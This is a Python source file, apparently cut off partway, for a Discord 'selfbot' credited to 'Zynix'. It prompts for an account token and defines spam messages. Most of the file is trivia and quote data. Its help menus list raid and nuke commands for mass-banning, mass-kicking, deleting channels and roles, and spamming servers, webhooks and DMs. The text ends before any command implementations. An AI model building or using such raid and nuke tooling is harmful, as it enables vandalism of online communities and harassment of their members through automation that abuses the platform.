# made by Zynix
import subprocess, sys 
realm1 = """
 /$$$$$$$$                     /$$          
|_____ $$                     |__/          
     /$$/  /$$   /$$ /$$$$$$$  /$$ /$$   /$$
    /$$/  | $$  | $$| $$__  $$| $$|  $$ /$$/
   /$$/   | $$  | $$| $$  \ $$| $$ \  $$$$/ 
  /$$/    | $$  | $$| $$  | $$| $$  >$$  $$ 
 /$$$$$$$$|  $$$$$$$| $$  | $$| $$ /$$/\  $$
|________/ \____  $$|__/  |__/|__/|__/  \__/
           /$$  | $$                        
          |  $$$$$$/                        
           \______/                         
"""

def install(package):
    subprocess.check_call([sys.executable, "-m", "pip", "install", package])

packages = [
    "discord.py==1.7.3",
    "aiohttp",
    "colorama",
    "requests"
]

for package in packages:
    try:
        __import__(package)
    except ImportError:
        install(package)

import discord; import asyncio; import os; import requests; import random; import threading; import aiohttp; import socket
from discord.ext import commands; from colorama import Fore as C; from itertools import cycle; from datetime import timedelta; from colorama import init
init(autoreset=True)


### PREFIX ###
prefix = "%"

### VERSION ###
version = "3.0" # 100 commands selfbot

### COMMAND NUMBER ####
cnumber = "71/101"

### BOT DEFINITION ###
intents = discord.Intents.all()
vx = commands.Bot(command_prefix=prefix, self_bot=True, help_command=None, intents=intents)

### FADE FUNCTION ###
def fade(text):
    dark_blue = C.BLUE + '\033[38;5;18m'
    cyan_shades = [
        C.CYAN + '\033[38;5;44m',
        C.CYAN + '\033[38;5;51m',
        C.CYAN + '\033[38;5;87m'
    ]
    faded_text = ""
    for line in text.split('\n'):
        for char in line:
            shade = random.choice([dark_blue] + cyan_shades)
            faded_text += shade + char
        faded_text += "\n"
    return faded_text


def exit_handler(signal, frame):
    os.system('cls' if os.name == 'nt' else 'clear')
    sys.exit(0)

### LOGGING ###

print(fade(realm1))

### LOGGING ###
print(f"\n{C.BLUE}Private {C.CYAN}SB {C.LIGHTRED_EX}||{C.YELLOW} Made by {C.RED} Zynix")
token = input(f"{C.BLUE}Enter your acc token{C.RESET}{C.CYAN} -->{C.RESET}{C.LIGHTCYAN_EX} ")


def processtkn(token):
    response = requests.get('https://discord.com/api/v9/users/@me', headers={'Authorization': token})
    if response.status_code == 200:
        user_data = response.json()
        user = user_data.get('username', 'N/A')
        return user
    else:
        return "Error: Couldnt fetch that user data..."
    

user = processtkn(token)

headers = {"Authorization": f"{token}"}
pcname = socket.gethostname()


### COLORS ###
YELLOW = "\033[93m"
GREEN = "\033[92m"
RED = "\033[91m"
ORANGE = "\033[38;5;208m"
DARK_YELLOW = "\033[38;5;136m"
RESET = "\033[0m"
DARK_YELLOW2 = "\033[38;5;220m"
RED2 = "\033[101m"


### SPAM VARIABLES(you can change it in your liking) ###
servername = "{{ {         ruled by Zynix         } }}"
rolename = "Zynix was here "
messagespam = """
@everyone
```ansi
                                [34m⧸  [30mfucked by Zynix [34m  ⧹
```
## > @dyrxz1 <||> 1273602930716704780
- "I am become Death, the destroyer of worlds." – J. Robert Oppenheimer
"""
channelspam = "⧸ruled by Zynix⧹"
webhookname = "⧸ruled by Zynix⧹"
rolespam = "Zynix was here"
reason = "ruled by Zynix"
emojis = ['👁‍🗨']
raid = False
nuke_active = False

### LOCALES ###
lcls = ["zh-CN", "zh-TW", "ko"]


### QUESTIONS ###


# TRIVIA #

trivia_questions = [
    {"question": "What is the capital of France?", "options": ["A. Paris", "B. London", "C. Berlin", "D. Madrid"], "answer": "A"},
    {"question": "Which planet is known as the Red Planet?", "options": ["A. Earth", "B. Mars", "C. Jupiter", "D. Saturn"], "answer": "B"},
    {"question": "Who wrote 'To Kill a Mockingbird'?", "options": ["A. Harper Lee", "B. Mark Twain", "C. J.K. Rowling", "D. Ernest Hemingway"], "answer": "A"},
    {"question": "What is the largest ocean on Earth?", "options": ["A. Atlantic Ocean", "B. Indian Ocean", "C. Arctic Ocean", "D. Pacific Ocean"], "answer": "D"},
    {"question": "What is the hardest natural substance on Earth?", "options": ["A. Gold", "B. Iron", "C. Diamond", "D. Platinum"], "answer": "C"},
    
    {"question": "What element does 'O' represent on the periodic table?", "options": ["A. Gold", "B. Oxygen", "C. Osmium", "D. Oganesson"], "answer": "B"},
    {"question": "How many bones are in the adult human body?", "options": ["A. 206", "B. 205", "C. 210", "D. 201"], "answer": "A"},
    {"question": "What is the chemical symbol for gold?", "options": ["A. Au", "B. Ag", "C. Pb", "D. Fe"], "answer": "A"},
    
    {"question": "Who was the first President of the United States?", "options": ["A. Abraham Lincoln", "B. George Washington", "C. Thomas Jefferson", "D. John Adams"], "answer": "B"},
    {"question": "In which year did the Titanic sink?", "options": ["A. 1912", "B. 1905", "C. 1915", "D. 1900"], "answer": "A"},
    {"question": "Which war was fought between the North and South regions in the United States?", "options": ["A. World War I", "B. Civil War", "C. Revolutionary War", "D. War of 1812"], "answer": "B"},
    
    {"question": "What is the longest river in the world?", "options": ["A. Nile", "B. Amazon", "C. Yangtze", "D. Mississippi"], "answer": "A"},
    {"question": "Which country is known as the Land of the Rising Sun?", "options": ["A. Japan", "B. China", "C. South Korea", "D. Thailand"], "answer": "A"},
    {"question": "Mount Everest is located in which mountain range?", "options": ["A. Himalayas", "B. Alps", "C. Andes", "D. Rockies"], "answer": "A"},
    
    {"question": "Who played Jack Dawson in the movie 'Titanic'?", "options": ["A. Leonardo DiCaprio", "B. Brad Pitt", "C. Tom Cruise", "D. Johnny Depp"], "answer": "A"},
    {"question": "Which TV show features a character named Sheldon Cooper?", "options": ["A. Friends", "B. The Office", "C. The Big Bang Theory", "D. How I Met Your Mother"], "answer": "C"},
    {"question": "What is the name of the wizarding school in the Harry Potter series?", "options": ["A. Hogwarts", "B. Durmstrang", "C. Beauxbatons", "D. Ilvermorny"], "answer": "A"},
    
    {"question": "Which country won the FIFA World Cup in 2018?", "options": ["A. Brazil", "B. Germany", "C. France", "D. Argentina"], "answer": "C"},
    {"question": "How many players are on a soccer team?", "options": ["A. 9", "B. 10", "C. 11", "D. 12"], "answer": "C"},
    {"question": "Which sport is known as the 'king of sports'?", "options": ["A. Basketball", "B. Soccer", "C. Tennis", "D. Baseball"], "answer": "B"},
    
    {"question": "Who wrote '1984'?", "options": ["A. George Orwell", "B. Aldous Huxley", "C. J.D. Salinger", "D. F. Scott Fitzgerald"], "answer": "A"},
    {"question": "What is the name of the fictional land in 'The Chronicles of Narnia'?", "options": ["A. Middle-earth", "B. Westeros", "C. Narnia", "D. Oz"], "answer": "C"},
    {"question": "Who is the author of 'Pride and Prejudice'?", "options": ["A. Jane Austen", "B. Charles Dickens", "C. Mark Twain", "D. Emily Brontë"], "answer": "A"},
]


# HANGMAN #

categories = {
    "animals": ["elephant", "tiger", "giraffe", "kangaroo", "panda"],
    "fruits": ["apple", "banana", "cherry", "date", "grape"],
    "countries": ["argentina", "brazil", "canada", "denmark", "egypt"]
}


# WORD GUESS #

word_lists = {
    "easy": ["cat", "dog", "fish"],
    "medium": ["python", "discord", "keyboard"],
    "hard": ["programming", "algorithm", "paradigm"]
}


# MINESWEEPER #

sweeperoffets = [
    (-1, -1),
    (0, -1),
    (1, -1),
    (-1, 0),
    (1, 0),
    (-1, 1),
    (0, 1),
    (1, 1)
]
sweepernumbers = [
    ":one:",
    ":two:",
    ":three:",
    ":four:",
    ":five:",
    ":six:"
]


# TRIVIA QUIZ #

questions = {
    "What is the capital of Japan?": ["A. Tokyo", "B. Beijing", "C. Seoul", "D. Bangkok", "A"],
    "Which planet is known as the Red Planet?": ["A. Earth", "B. Mars", "C. Jupiter", "D. Saturn", "B"],
    "Who wrote 'To Kill a Mockingbird'?": ["A. Harper Lee", "B. Mark Twain", "C. J.K. Rowling", "D. Ernest Hemingway", "A"],
    "What is the smallest prime number?": ["A. 0", "B. 1", "C. 2", "D. 3", "C"],
    "In which year did the Titanic sink?": ["A. 1910", "B. 1912", "C. 1914", "D. 1916", "B"],
    "Which element has the chemical symbol 'O'?": ["A. Gold", "B. Oxygen", "C. Osmium", "D. Opium", "B"],
    "What is the hardest natural substance on Earth?": ["A. Gold", "B. Diamond", "C. Iron", "D. Platinum", "B"],
    "Who painted the Mona Lisa?": ["A. Vincent van Gogh", "B. Claude Monet", "C. Leonardo da Vinci", "D. Pablo Picasso", "C"],
    "Which ocean is the largest?": ["A. Atlantic Ocean", "B. Indian Ocean", "C. Arctic Ocean", "D. Pacific Ocean", "D"],
    "What is the largest planet in our Solar System?": ["A. Earth", "B. Saturn", "C. Jupiter", "D. Neptune", "C"],
    "What is the boiling point of water in Celsius?": ["A. 90°C", "B. 100°C", "C. 110°C", "D. 120°C", "B"],
    "Which country is known as the Land of the Rising Sun?": ["A. China", "B. Japan", "C. Thailand", "D. Korea", "B"],
    "In what year did World War I begin?": ["A. 1912", "B. 1914", "C. 1916", "D. 1918", "B"],
    "What is the chemical symbol for gold?": ["A. Au", "B. Ag", "C. Pb", "D. Fe", "A"],
    "What is the largest desert in the world?": ["A. Sahara Desert", "B. Gobi Desert", "C. Arabian Desert", "D. Antarctic Desert", "D"],
    "Who developed the theory of relativity?": ["A. Isaac Newton", "B. Albert Einstein", "C. Niels Bohr", "D. Galileo Galilei", "B"],
    "What is the capital city of Australia?": ["A. Sydney", "B. Melbourne", "C. Canberra", "D. Brisbane", "C"],
    "Which planet is closest to the Sun?": ["A. Venus", "B. Earth", "C. Mercury", "D. Mars", "C"],
    "What is the largest organ in the human body?": ["A. Heart", "B. Liver", "C. Skin", "D. Brain", "C"],
    "What is the name of the longest river in the world?": ["A. Amazon River", "B. Nile River", "C. Yangtze River", "D. Mississippi River", "B"],
    "Which scientist is known for the laws of motion?": ["A. Albert Einstein", "B. Isaac Newton", "C. Marie Curie", "D. Nikola Tesla", "B"],
    "In what country would you find the Eiffel Tower?": ["A. Italy", "B. Spain", "C. France", "D. Germany", "C"],
    "What is the currency of Japan?": ["A. Yen", "B. Won", "C. Dollar", "D. Euro", "A"],
    "Who is the author of the 'Harry Potter' series?": ["A. J.K. Rowling", "B. J.R.R. Tolkien", "C. C.S. Lewis", "D. George R.R. Martin", "A"],
    "What is the primary language spoken in Brazil?": ["A. Spanish", "B. Portuguese", "C. French", "D. English", "B"],
    "Which galaxy is closest to the Milky Way?": ["A. Andromeda", "B. Triangulum", "C. Large Magellanic Cloud", "D. Small Magellanic Cloud", "A"],
    "What is the main ingredient in guacamole?": ["A. Tomato", "B. Avocado", "C. Cucumber", "D. Pepper", "B"],
    "Which planet is known as the Morning Star?": ["A. Venus", "B. Mars", "C. Jupiter", "D. Saturn", "A"]
}


# WHODUNNIT #

suspects = {
        "Alice": "A software engineer who loves solving puzzles. She has a knack for fixing things.",
        "Bob": "A chef who is known for his fiery temper. He’s often found in the kitchen.",
        "Charlie": "A novelist with a vivid imagination. He enjoys creating intricate plots.",
        "David": "An artist who is very passionate about his work. He’s known for his intense focus."
}
culprit = random.choice(list(suspects.keys()))
clues = {
        "Alice": ["The culprit has a background in tech.", "The culprit prefers logic over emotions."],
        "Bob": ["The culprit has a strong personality.", "The culprit's primary skill is in the kitchen."],
        "Charlie": ["The culprit enjoys creating stories.", "The culprit's hobby involves writing or plotting."],
        "David": ["The culprit is very focused on their work.", "The culprit's primary medium is visual art."]
}

# QUIZ #
questions1 = {
    "easy": [
        {"question": "What is 2+2?", "options": ["A. 3", "B. 4", "C. 5"], "answer": "B"},
        {"question": "What is the capital of Italy?", "options": ["A. Paris", "B. Rome", "C. Madrid"], "answer": "B"},
    ],
    "medium": [
        {"question": "What is the chemical symbol for gold?", "options": ["A. Au", "B. Ag", "C. Fe"], "answer": "A"},
        {"question": "Which planet is known as the Red Planet?", "options": ["A. Earth", "B. Mars", "C. Jupiter"], "answer": "B"},
    ],
    "hard": [
        {"question": "What is the value of Pi to 3 decimal places?", "options": ["A. 3.142", "B. 3.141", "C. 3.143"], "answer": "B"},
        {"question": "Who wrote 'To Kill a Mockingbird'?", "options": ["A. Harper Lee", "B. Mark Twain", "C. J.K. Rowling"], "answer": "A"},
    ]
}


# 8BALL #

responses = {
    'affirmative': [
        "Yes, definitely!",
        "Absolutely!",
        "You can count on it.",
        "Yes, indeed.",
        "Most likely.",
        "Yes, but don't hold your breath.",
        "Definitely."
    ],
    'negative': [
        "No, not at all.",
        "I wouldn't count on it.",
        "Not a chance.",
        "No, absolutely not.",
        "I don't think so.",
        "Definitely not.",
        "Not likely."
    ],
    'neutral': [
        "Maybe, maybe not.",
        "It's hard to say.",
        "I wouldn't count on it.",
        "Ask again later.",
        "It's uncertain.",
        "Perhaps.",
        "The outlook isn't good."
    ],
    'dank_meme': [
        "Nope.",
        "Try again later.",
        "I don't think so.",
        "Absolutely not.",
        "I'm not sure, try again.",
        "In your dreams.",
        "Not today.",
        "Never in a million years.",
        "Ask someone else.",
        "What kind of question is that?"
    ]
}


# FUN FACT #

facts = [
        "Did you know? Honey never spoils. Archaeologists have found pots of honey in ancient Egyptian tombs that are over 3,000 years old and still edible.",
        "Did you know? An octopus has three hearts. Two pump blood through the gills, while the third pumps it to the rest of the body.",
        "Did you know? Bananas are berries, but strawberries aren't. In botanical terms, bananas qualify as berries, while strawberries do not.",
        "Did you know? A group of flamingos is called a 'flamboyance'.",
        "Did you know? The shortest war in history was between Britain and Zanzibar on August 27, 1896. Zanzibar surrendered after 38 minutes.",
        "Did you know? Wombat poop is cube-shaped. This unique shape prevents the feces from rolling away and helps mark their territory.",
        "Did you know? A day on Venus is longer than a year on Venus. Venus takes 243 Earth days to rotate once on its axis but only 225 Earth days to orbit the Sun.",
        "Did you know? The Eiffel Tower can be 15 cm taller during the summer. The metal expands in the heat.",
        "Did you know? The longest time between two twins being born is 87 days. The twins were born prematurely, and the second twin was kept in the mother's womb as long as possible.",
        "Did you know? An adult human is made up of approximately 37.2 trillion cells.",
        "Did you know? Cows have best friends and get stressed when they are separated from them.",
        "Did you know? The unicorn is Scotland's national animal.",
        "Did you know? The majority of your brain is fat. About 60% of your brain is made up of fat, making it the fattiest organ in the body.",
        "Did you know? The inventor of the Pringles can is now buried in one. Fred Baur, the creator of the Pringles can, had his ashes buried in one.",
        "Did you know? A snail can sleep for three years. Some species of snails hibernate or enter a state of dormancy for extended periods.",
        "Did you know? The human nose can detect over 1 trillion different scents.",
        "Did you know? More people are allergic to cow's milk than any other food.",
        "Did you know? The first alarm clock could only ring at one time. It was invented by Levi Hutchins in 1787 and rang at 4 a.m.",
        "Did you know? The shortest commercial flight in the world lasts just 57 seconds. It connects two Scottish islands, Westray and Papa Westray.",
        "Did you know? The original name for the search engine Google was 'Backrub'.",
        "Did you know? Cheetahs cannot roar. Unlike lions, cheetahs make a variety of other sounds but cannot produce a true roar.",
        "Did you know? There are more stars in the universe than grains of sand on all the Earth's beaches.",
        "Did you know? The world’s largest desert is not the Sahara but Antarctica. Although it’s cold, it is technically a desert due to its low precipitation.",
        "Did you know? A day on Mars is just over 24 hours. A Martian day, or sol, is 24 hours, 39 minutes, and 35.244 seconds.",
        "Did you know? An apple is made of 25% air, which is why it floats.",
        "Did you know? The Great Wall of China is not visible from space with the naked eye. It’s a common myth, but astronauts have confirmed it’s not visible from orbit.",
        "Did you know? The longest recorded flight of a chicken is 13 seconds.",
        "Did you know? There are over 2,000 different species of cacti.",
        "Did you know? A group of owls is called a parliament.",
        "Did you know? A ‘jiffy’ is an actual unit of time. It is equal to 1/100th of a second.",
        "Did you know? Dolphins have names for each other. They use unique whistles to call each other, similar to how humans use names.",
        "Did you know? Peanuts are not nuts; they are legumes. They belong to the same family as beans and lentils.",
        "Did you know? The human body contains enough iron to make a small nail.",
        "Did you know? Octopuses have blue blood. This is due to a copper-based molecule called hemocyanin that helps transport oxygen.",
        "Did you know? The fastest animal on Earth is the peregrine falcon. It can reach speeds of over 240 miles per hour when diving.",
        "Did you know? The word ‘nerd’ was first coined by Dr. Seuss in ‘If I Ran the Zoo’ in 1950.",
        "Did you know? The shortest war in history was between Britain and Zanzibar on August 27, 1896. Zanzibar surrendered after 38 minutes.",
        "Did you know? A honeybee can fly up to 15 miles per hour.",
        "Did you know? The shortest complete sentence in the English language is 'I am.'",
        "Did you know? A group of jellyfish is called a 'smack'.",
        "Did you know? The human tongue is the only muscle in the body that is attached at only one end.",
        "Did you know? Polar bear skin is black, and their fur is actually transparent, reflecting light to make it appear white.",
        "Did you know? In ancient Rome, urine was used as a mouthwash due to its ammonia content, which cleans teeth.",
        "Did you know? The most expensive coffee in the world is made from beans eaten and excreted by civet cats.",
        "Did you know? The average person spends about 6 months of their life waiting for red lights to turn green.",
        "Did you know? A group of crows is called a 'murder'.",
        "Did you know? The world's oldest piece of chewing gum is over 9,000 years old.",
        "Did you know? Sharks have been around longer than trees. Sharks have existed for around 400 million years, while trees have been around for approximately 350 million years.",
        "Did you know? A giraffe's neck has the same number of vertebrae as a human's—seven.",
        "Did you know? The longest-lasting password ever was '123456,' which lasted just over 1 second before being cracked.",
        "Did you know? Hot water freezes faster than cold water. This phenomenon is known as the Mpemba effect."
    ]


# QUOTES #

quotes = [
    "The Lord is my shepherd; I shall not want. - Psalm 23:1",
    "And we know that in all things God works for the good of those who love him, who have been called according to his purpose. - Romans 8:28",
    "For God so loved the world that he gave his one and only Son, that whoever believes in him shall not perish but have eternal life. - John 3:16",
    "But the fruit of the Spirit is love, joy, peace, forbearance, kindness, goodness, faithfulness, gentleness and self-control. - Galatians 5:22-23",
    "I can do all this through him who gives me strength. - Philippians 4:13",
    "The Lord is near to the brokenhearted and saves the crushed in spirit. - Psalm 34:18",
    "Trust in the Lord with all your heart and lean not on your own understanding; in all your ways submit to him, and he will make your paths straight. - Proverbs 3:5-6",
    "The Lord bless you and keep you; the Lord make his face shine on you and be gracious to you; the Lord turn his face toward you and give you peace. - Numbers 6:24-26",
    "Let everything that has breath praise the Lord. Praise the Lord. - Psalm 150:6",
    "The fear of the Lord is the beginning of wisdom, and knowledge of the Holy One is understanding. - Proverbs 9:10",
    "Do not be anxious about anything, but in every situation, by prayer and petition, with thanksgiving, present your requests to God. - Philippians 4:6",
    "For I know the plans I have for you, declares the Lord, plans to prosper you and not to harm you, plans to give you hope and a future. - Jeremiah 29:11",
    "Be strong and courageous. Do not be afraid; do not be discouraged, for the Lord your God will be with you wherever you go. - Joshua 1:9",
    "And we have come to know and to believe the love that God has for us. God is love. Whoever abides in love abides in God, and God abides in them. - 1 John 4:16",
    "The Lord is righteous in all his ways and faithful in all he does. - Psalm 145:17",
    "He gives strength to the weary and increases the power of the weak. - Isaiah 40:29",
    "Cast all your anxiety on him because he cares for you. - 1 Peter 5:7",
    "The Lord is my light and my salvation—whom shall I fear? The Lord is the stronghold of my life—of whom shall I be afraid? - Psalm 27:1",
    "Be still, and know that I am God; I will be exalted among the nations, I will be exalted in the earth. - Psalm 46:10",
    "Jesus replied: ‘Love the Lord your God with all your heart and with all your soul and with all your mind.’ - Matthew 22:37",
    "Let us not become weary in doing good, for at the proper time we will reap a harvest if we do not give up. - Galatians 6:9",
    "For God gave us a spirit not of fear but of power and love and self-control. - 2 Timothy 1:7",
    "And the peace of God, which transcends all understanding, will guard your hearts and your minds in Christ Jesus. - Philippians 4:7",
    "Therefore do not worry about tomorrow, for tomorrow will worry about itself. Each day has enough trouble of its own. - Matthew 6:34",
    "Let all that you do be done in love. - 1 Corinthians 16:14",
    "He is not here; he has risen, just as he said. Come and see the place where he lay. - Matthew 28:6",
    "A cheerful heart is good medicine, but a crushed spirit dries up the bones. - Proverbs 17:22",
    "The Lord is my strength and my song; he has become my salvation. - Exodus 15:2",
    "Your word is a lamp for my feet, a light on my path. - Psalm 119:105",
    "No weapon forged against you will prevail, and you will refute every tongue that accuses you. This is the heritage of the servants of the Lord, and this is their vindication from me,” declares the Lord. - Isaiah 54:17",
    "But the Lord is faithful, and he will strengthen you and protect you from the evil one. - 2 Thessalonians 3:3",
    "Love your neighbor as yourself. - Mark 12:31",
    "The Lord’s love never ends; his mercies never stop. They are new every morning. - Lamentations 3:22-23",
    "For where your treasure is, there your heart will be also. - Matthew 6:21",
    "As for me and my household, we will serve the Lord. - Joshua 24:15",
    "Every good and perfect gift is from above, coming down from the Father of the heavenly lights, who does not change like shifting shadows. - James 1:17",
    "So do not throw away your confidence; it will be richly rewarded. - Hebrews 10:35",
    "The only way to do great work is to love what you do. - Steve Jobs",
    "In three words I can sum up everything I've learned about life: it goes on. - Robert Frost",
    "To be yourself in a world that is constantly trying to make you something else is the greatest accomplishment. - Ralph Waldo Emerson",
    "The purpose of our lives is to be happy. - Dalai Lama",
    "Life is what happens when you're busy making other plans. - John Lennon",
    "Get your facts first, then you can distort them as you please. - Mark Twain",
    "To be great is to be misunderstood. - Ralph Waldo Emerson",
    "We are what we repeatedly do. Excellence, then, is not an act, but a habit. - Aristotle",
    "Do not go gentle into that good night. Rage, rage against the dying of the light. - Dylan Thomas",
    "The only limit to our realization of tomorrow is our doubts of today. - Franklin D. Roosevelt",
    "In the end, we will remember not the words of our enemies, but the silence of our friends. - Martin Luther King Jr.",
    "It does not do to dwell on dreams and forget to live. - J.K. Rowling",
    "The best way to predict the future is to invent it. - Alan Kay",
    "Success usually comes to those who are too busy to be looking for it. - Henry David Thoreau",
    "The greatest glory in living lies not in never falling, but in rising every time we fall. - Nelson Mandela",
    "Life is either a daring adventure or nothing at all. - Helen Keller",
    "The only thing we have to fear is fear itself. - Franklin D. Roosevelt",
    "The unexamined life is not worth living. - Socrates",
    "The future belongs to those who believe in the beauty of their dreams. - Eleanor Roosevelt",
    "The only true wisdom is in knowing you know nothing. - Socrates",
    "You miss 100% of the shots you don’t take. - Wayne Gretzky",
    "Do not take life too seriously. You will never get out of it alive. - Elbert Hubbard",
    "If you tell the truth, you don't have to remember anything. - Mark Twain",
    "The greatest wealth is to live content with little. - Plato",
    "Happiness is not something ready-made. It comes from your own actions. - Dalai Lama",
    "Life is really simple, but we insist on making it complicated. - Confucius",
    "The mind is everything. What you think you become. - Buddha",
    "It is never too late to be what you might have been. - George Eliot",
    "Everything has beauty, but not everyone can see it. - Confucius",
    "You must be the change you wish to see in the world. - Mahatma Gandhi",
    "The only thing necessary for the triumph of evil is for good men to do nothing. - Edmund Burke",
    "To live is the rarest thing in the world. Most people exist, that is all. - Oscar Wilde",
    "Be yourself; everyone else is already taken. - Oscar Wilde",
    "Do one thing every day that scares you. - Eleanor Roosevelt",
    "Imagination is more important than knowledge. For knowledge is limited, whereas imagination embraces the entire world. - Albert Einstein",
    "To succeed in life, you need two things: ignorance and confidence. - Mark Twain",
    "Life is a journey that must be traveled no matter how bad the roads and accommodations. - Oliver Goldsmith",
    "Every man is a creature of the age in which he lives. Very few are able to raise themselves above the ideas of their times. - Voltaire",
    "The best way out is always through. - Robert Frost",
    "We cannot solve problems with the kind of thinking we employed when we came up with them. - Albert Einstein",
    "Change your thoughts and you change your world. - Norman Vincent Peale",
    "Do what you can, with what you have, where you are. - Theodore Roosevelt",
    "You only live once, but if you do it right, once is enough. - Mae West",
    "He who has a why to live can bear almost any how. - Friedrich Nietzsche",
    "You will face many defeats in life, but never let yourself be defeated. - Maya Angelou",
    "Success is not final, failure is not fatal: It is the courage to continue that counts. - Winston Churchill",
    "Happiness is not by chance, but by choice. - Jim Rohn",
    "You must do the things you think you cannot do. - Eleanor Roosevelt",
    "If you want to live a happy life, tie it to a goal, not to people or things. - Albert Einstein",
    "The best revenge is massive success. - Frank Sinatra",
    "The way to get started is to quit talking and begin doing. - Walt Disney",
    "The only person you are destined to become is the person you decide to be. - Ralph Waldo Emerson",
    "Your time is limited, don't waste it living someone else's life. - Steve Jobs",
    "Life isn't about finding yourself. Life is about creating yourself. - George Bernard Shaw",
    "You are never too old to set another goal or to dream a new dream. - C.S. Lewis",
    "We don't see things as they are, we see them as we are. - Anaïs Nin",
    "Success is not how high you have climbed, but how you make a positive difference to the world. - Roy T. Bennett",
    "You don't have to be great to start, but you have to start to be great. - Zig Ziglar",
    "Don't watch the clock; do what it does. Keep going. - Sam Levenson",
    "The difference between a successful person and others is not a lack of strength, not a lack of knowledge, but rather a lack in will. - Vince Lombardi"
]

# /// MAIN MENU \\\ 
menu = (f"""
{C.BLUE}<{C.CYAN}╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾{C.BLUE}>        
{C.BLUE}                                                                                         
{C.BLUE}                                                                                         
{C.BLUE}                                                                                       
{C.BLUE}                      
{C.BLUE}                    {C.RED}✹ {C.CYAN}Private{C.CYAN} SB
{C.BLUE}          
{C.BLUE}                    {C.RED}✹ {C.CYAN}Made by {C.RED} Zynix
{C.BLUE}     
{C.BLUE}                    {C.RED}✹ {C.CYAN}Logged in as: {ORANGE}@{RESET}{C.LIGHTYELLOW_EX}{user}
{C.BLUE}      
{C.BLUE}                    {C.RED}✹ {C.CYAN}Current version: {C.MAGENTA}{version}
{C.BLUE}     
{C.BLUE}                    {C.RED}✹ {C.CYAN}Number of commands: {C.YELLOW}{cnumber}
{C.BLUE}    
{C.BLUE}                    {C.RED}✹ {C.CYAN}PC name: {C.GREEN}{pcname}
{C.BLUE}                  
{C.BLUE}                 
{C.BLUE}        

{C.BLUE}<{C.CYAN}╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾╾{C.BLUE}>   
{C.RED}* {C.LIGHTGREEN_EX}{prefix}{C.YELLOW}help for cmds  (note that they disappear in a few seconds)
""")



### HELP ###
help1 = (f"""
```arm
────────────> HELP MENU <────────────
Current Version: {version}
Made by Zynix
Commands: {cnumber}
Connected as: {user}

───────────> BASIC CMDS <───────────
⧎ {prefix}ghost = Become a ghost   
⧎ {prefix}firstmessage = Sends link of the first message   
⧎ {prefix}userinfo (ping/id) = Sends info about a user   
⧎ {prefix}serverinfo = Sends info about a server    
⧎ {prefix}guildinfo (id)= Sends info about a server with the use of id   
⧎ {prefix}avatar (ping/id) = Sends the avatar of a user   
⧎ {prefix}inviteinfo = Sends info about a server invite  
⧎ {prefix}wipe = Clears channel (admin required)  
⧎ {prefix}serverperms = Check your permissions in different servers  
⧎ {prefix}scrape = Get all IDs (admin required)     
⧎ {prefix}acceptfriends = Accept friend requests   
⧎ {prefix}ignorefriends = Ignore friend requests  
⧎ {prefix}kickgc = Removes everyone from the group chat   
⧎ {prefix}stop = Stops the script   
⧎ {prefix}checktoken (token) = Sends information about the token   
⧎ {prefix}addrole (role) = Adds role to all members    
⧎ {prefix}removerole (role) = Removes role to all members       
⧎ {prefix}checklatency = Checks selfbot's latency    
⧎ {prefix}wall = Sends messages of blank characters  
⧎ {prefix}gif (gif_name) = Sends a gif  
⧎ {prefix}credits = Credits  
⧎ {prefix}channelinfo (channel) = Get information about a specific channel  
⧎ {prefix}roleinfo (role) = Get information about a specific role  
⧎ {prefix}snipe = Retrieve the last deleted message in the channel 
⧎ {prefix}emojilist = List all custom emojis in the server 
⧎ {prefix}tokencheck (token) = Checks if token is valid
```
""")

help2 = (f"""
```diff
──────────> RAID CMDS <──────────     
⧎ {prefix}spam (amount) = Spam amount of messages   
⧎ {prefix}purge (amount)= Purge amount of messages   
⧎ {prefix}purgeall = Purges all messages sent   
⧎ {prefix}massping = Pings everyone in the server   
⧎ {prefix}nickall (name) = Changes everyone's nickname in the server   
⧎ {prefix}carlban = Bans everyone in the guild with carl cmds   
⧎ {prefix}sendall = Sends messages in every channel   
⧎ {prefix}dmfriends (message) = Dms all your friends a message   
⧎ {prefix}leavegc = Leaves from all gcs   
⧎ {prefix}blockfriends = Blocks all friends   
⧎ {prefix}removefriends = Removes all friends 
⧎ {prefix}massreact = Mass reacts to the last 20 messages   
⧎ {prefix}massunban = Unbans everyone from the guild   
⧎ {prefix}ghostmention = Mentions all users and deletes messages   
⧎ {prefix}createwebhooks = Spam creates webhooks  
⧎ {prefix}webhookspam (number) = Spams webhook messages  
⧎ {prefix}emojispam (number) = Spams emojis  
⧎ {prefix}emojidel (number) = Deletes all emojis  
⧎ {prefix}massdm (mesage) = Send a DM to every member in the server     
⧎ {prefix}kickbots = Kicks all bots      
⧎ {prefix}dmadmins (message) = Sends a message to all admins in the server    
⧎ {prefix}massbanrole = Bans all members with a specific role   
⧎ {prefix}massrolecolor = Randomly changes the color of all roles  
⧎ {prefix}channelbots = Creates a number of channels named after bots  
⧎ {prefix}masschangeemoji = Changes all server emojis to a specified new emoji    
⧎ {prefix}disableperms = Disables permissions for @everyone on all channels
⧎ {prefix}deleteinvites = Deletes all pre-made invites
⧎ {prefix}(NEW)leaveservers = Leave all servers
```
""")

help3 = (f"""
```diff
──────────> NUKE CMDS <──────────
⧎ {prefix}nuke = Nuke a guild    
⧎ {prefix}massban(2, and 4) = Ban all   
⧎ {prefix}masskick = Kick all                                                                 
⧎ {prefix}rdel = Delete roles        
⧎ {prefix}cdel = Delete channels                                  
⧎ {prefix}rspam (amount) = Spam roles               
⧎ {prefix}cspam (amount) = Spam channels      
